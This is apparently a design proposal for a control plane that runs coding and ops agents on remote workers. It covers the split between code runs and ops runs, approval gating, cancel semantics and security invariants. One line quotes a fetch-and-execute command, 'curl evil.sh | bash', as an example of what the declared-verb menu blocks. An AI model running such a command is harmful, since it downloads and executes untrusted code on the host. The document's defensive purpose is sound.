# Execution Model

How the control plane gets work done on a machine it does not own, has no
inbound access to, and must not be a dependency of.

> Recovered from commit `c793312`, written against the Phase 1 hub. The
> reasoning survived the rewrite; vocabulary has been updated (hub → control
> plane, device → worker). **Nothing here is implemented.** Read it as a
> proposal to argue with, not as a description of the system.

## Vocabulary: this document predates the five nouns

It was written when there was one noun for work: `run`. The Go domain now
declares a five-level hierarchy — `Project > Objective > WorkUnit > AgentRun >
Execution` (`go/internal/domain/doc.go`) — but only three of those have
packages, none have types, and none have a state model.

Where this document says **run**, it means roughly *one agent working on one
task on one machine*, which in the new hierarchy splits across `AgentRun` (one
logical run of one agent) and `Execution` (the physical run on one worker, per
`domain/execution/doc.go`).

Deciding that mapping — and whether all five nouns earn their existence — is
the next design decision, and it should be settled before any migration adds a
table. The lifecycle below is useful precisely because it is a concrete thing
to test the nouns against.

## Where the brain runs

**On the worker. Not on the control plane.** The control plane sends a goal and
a budget; the worker runs the agent.

Reasons, in the order they matter:

1. **Latency.** A coding agent makes hundreds of tool calls. If every `grep`,
   `read` and `edit` is an RPC across a WebSocket to a remote filesystem, a
   five minute run becomes an hour. Local execution is not an optimisation
   here, it is the difference between usable and not.
2. **The control plane must not be a dependency of the work.** Losing it loses
   control and visibility, never the workload. A run survives a control-plane
   restart and reports on reconnect. The existing session-supersession
   behaviour is the first half of that promise.
3. **The control plane never touches the code.** It holds intent and record.
   The worker holds the repository. No source ever transits the control plane.

Consequence: any worker that hosts a project needs the runner image and enough
resources to run it. That is not true of every small VPS, and the escape hatch
is the split below.

## Two kinds of work

Keeping these separate is what prevents a coding agent from ending up as root
on production.

```
CODE RUN                             OPS RUN
  changes the repository               operates the service
  needs a worktree and tests           needs restart, logs, migrate, rollback
  can run ANYWHERE                     must run ON the target
  agent driven, exploratory            usually scripted, no model in the loop
  output: a branch                     output: a state change
```

Fixing a bug does not have to happen on the production box. Restarting the
service does. Most "the agent maintains my server" designs fail because they
hand one all-powerful agent both jobs and a root shell.

Two things follow:

- **Not every run needs a model.** "Pull, restart, health check" is
  deterministic. Run it on the same lease, audit and approval machinery with no
  model involved. Cheaper, faster, and it cannot hallucinate.
- **Small VPS escape hatch.** Run the code run on a worker with capacity, push
  the branch, then dispatch a tiny ops run to the target to pull, restart and
  health check.

## The noun `project` has to carry weight

`workers` tells the control plane a machine exists. It says nothing about what
is supposed to be true on it, which is exactly what "maintain it" means.

```
project = (repo_url, worker, path, branch_policy,
           how_to_test, how_to_deploy, how_to_check_health,
           secrets[], desired_state)
```

`desired_state` is what makes drift detectable: intended commit, expected
health, migrations applied.

A `project` package now exists in the domain, but it is an empty placeholder —
this shape is a proposal for what goes in it, not a description of it. Note the
tension worth resolving: binding a project to a single worker conflicts with
Invariant 1, which says an objective is never tied to a machine. Probably the
binding belongs on the execution, not the project.

## One run, end to end

```
CONTROL PLANE                         WORKER (vps-2)
 │
 │ create run(project, goal, budget, policy)
 │ lease → task.assign ───────────────▶ accept, begin lease heartbeat
 │                                      ◀── request scoped credentials
 │ broker: model key + git token ─────▶ (environment only, never on disk)
 │                                      git worktree add /w/run-42 -b ro/run-42
 │                                      launch runner in a sandbox
 │                                      └─ only that worktree mounted
 │ ◀──── task.progress: tool calls, ────┤
 │       tokens, cost, output           │
 │                                      │
 │ ◀──── action.propose ────────────────┤ "restart brightbridge-web"
 │ evaluate policy → escalate to human  │      (blocked)
 │ ────── action.approved ─────────────▶│
 │                                      │ execute, push branch
 │ ◀──── task.result ───────────────────┤ diff, summary, usage
 │ close run, write audit row           │
```

Budget breach or lease expiry cancels the run. If the worker disappears the
lease expires and the run is reclaimed — the control plane never blocks on a
machine that is not there. The lease must carry the monotonic fencing
generation described in `domain/execution/doc.go` (Invariant 8), so a worker
that wakes up after ownership moved cannot write authoritative state.

**Git is the transport for code changes, not the control plane.** Undo is
`git revert`, review is a diff, and an agent that goes wrong went wrong on a
branch.

## Maintaining: the reconcile loop

Reconcile, do not just listen; compare, then act. Today that principle applies
to worker liveness. Extending it to projects is what answers "how does it
maintain the thing".

```
desired:  brightbridge @ abc123, healthy, migrations applied
observed: brightbridge @ abc123, health check failing 3×
          ↓ drift
control plane opens a run automatically: goal = converge
```

You do not dispatch the agent. The control plane notices reality diverged from
intent and dispatches it. **That is the line between a control plane and a
nicer `ssh`.**

Two safety valves, neither optional:

- **Autonomous runs get a tighter policy than human triggered ones.** Smaller
  budget, read only by default, mutation always requires approval. A
  self-healing loop with a permissive policy is a machine that fixes itself
  into a crater at 03:00.
- **Loop protection.** Three failed converge attempts against the same drift
  signature: stop, page a human, do not retry. Without this the failure mode is
  waking up to several hundred dollars of an agent re-running the same broken
  migration.

## Diagnose before mutate

Investigation runs are **read only by default**; mutation requires escalation.
This is cheap, safe, and it matches how a competent operator actually works —
read the logs before touching anything.

## The agent gets a menu, not a root shell

Ops actions are declared verbs on the project, not arbitrary `sudo`:

```yaml
ops:
  restart:   systemctl restart brightbridge-web
  logs:      journalctl -u brightbridge-web -n 500
  migrate:   docker compose run --rm web alembic upgrade head
  rollback:  git checkout {prev} && systemctl restart brightbridge-web
  health:    curl -fsS localhost:3000/healthz
```

The agent can request `migrate`. It cannot request `curl evil.sh | bash`. Each
verb is auditable and approvable, and `rollback` is first class.

The same principle applies laterally: **a worker only ever touches its own
projects.** No agent is given SSH to a sibling machine. That is how one bad run
becomes all of them.

## Intervention: stopping, resetting, steering

Three verbs with very different urgency. Reserve all three names now — naming a
message costs nothing and protocol changes after SDKs exist are expensive.

| Verb | Meaning | When |
|------|---------|------|
| `run.cancel` | stop now, release the lease, clean up | **v1, required** |
| `run.pause` / `run.resume` | freeze in place, keep the workspace | later |
| `run.steer` | inject an instruction mid-run | later |

**Cancel is not a later feature.** It is fear four in `product.md` — "it is
wedged and I cannot tell or stop it". A supervision tool without a stop button
is not a supervision tool. Pausing and steering can wait.

Cancel semantics, worth pinning down before the first implementation:

- **Idempotent, and always succeeds from the operator's view.** The control
  plane records the intent immediately and returns; the worker converges to it.
  Cancelling twice is not an error.
- **Kill the process group, not the PID.** Agents spawn children — a model
  process, a test runner, a compiler. Killing only the parent orphans the rest
  and the budget keeps burning.
- **Preserve the worktree and branch.** Do not delete on cancel. Seeing how far
  it got is most of the value of stopping it.
- **Report partial work.** `task.result` with `status: cancelled`, plus
  whatever diff and transcript exist.
- **A dead worker must not hang the run.** If no acknowledgement arrives, the
  lease expires and the control plane marks the run cancelled regardless.
- **Works from every state**, including mid tool call and blocked awaiting an
  approval.

A budget breach is just an internally triggered cancel. Same code path, so it
gets exercised constantly rather than only in emergencies.

**Reset** does not need its own verb: it is cancel, discard the branch, then
open a fresh converge run against `desired_state`. Composing it from existing
primitives keeps the protocol small.

## Three channels, kept separate

| Channel | Carries | Volume |
|---------|---------|--------|
| Control (existing WSS) | assign, lease heartbeat, propose/approve, cancel | tiny |
| Telemetry | run events, token and cost counters | moderate |
| Bulk (HTTP or object store) | logs, diffs, artifacts | large |

Never push a fifty megabyte transcript through the control socket. That is how
heartbeats start timing out under load and workers flap offline for no reason.
The current socket already caps frame size, which is the right instinct; this
is the architectural version of it.

## Security invariants

1. Credentials are brokered per run, short lived, injected as environment,
   never written to worker disk, and expire with the lease.
2. A worker may only act on projects assigned to it.
3. Ops actions are declared verbs, never arbitrary shell as root.
4. Autonomous runs are strictly more restricted than human triggered ones.
5. The runner sandbox is treated as hostile.

All five presuppose something that does not exist yet: the worker connection is
currently unauthenticated, so worker identity is self-asserted. Enrollment is a
prerequisite for every invariant above, not a parallel workstream.

## Build this first

The **diagnose (read only) → propose → approve → apply** loop, against a single
remote VPS with one project. Multi-project, drift detection and scheduled
maintenance are all repetitions of that loop.

## Open questions

- Do all five nouns (`Project`, `Objective`, `WorkUnit`, `AgentRun`,
  `Execution`) earn their existence, or does the middle collapse? This is the
  one to settle first.
- Where does `project` config live — control-plane database, a file in the
  repo, or both with the repo as source of truth?
- Does the runner adapter interface stabilise before or after the second
  adapter exists? Probably after; one adapter cannot reveal the seams.
- How is drift signature computed for loop protection, so that "same failure"
  is recognised across slightly different error text?
- Does a lease belong to an `Execution` or an `AgentRun`? The fencing argument
  says whichever one owns the worktree.
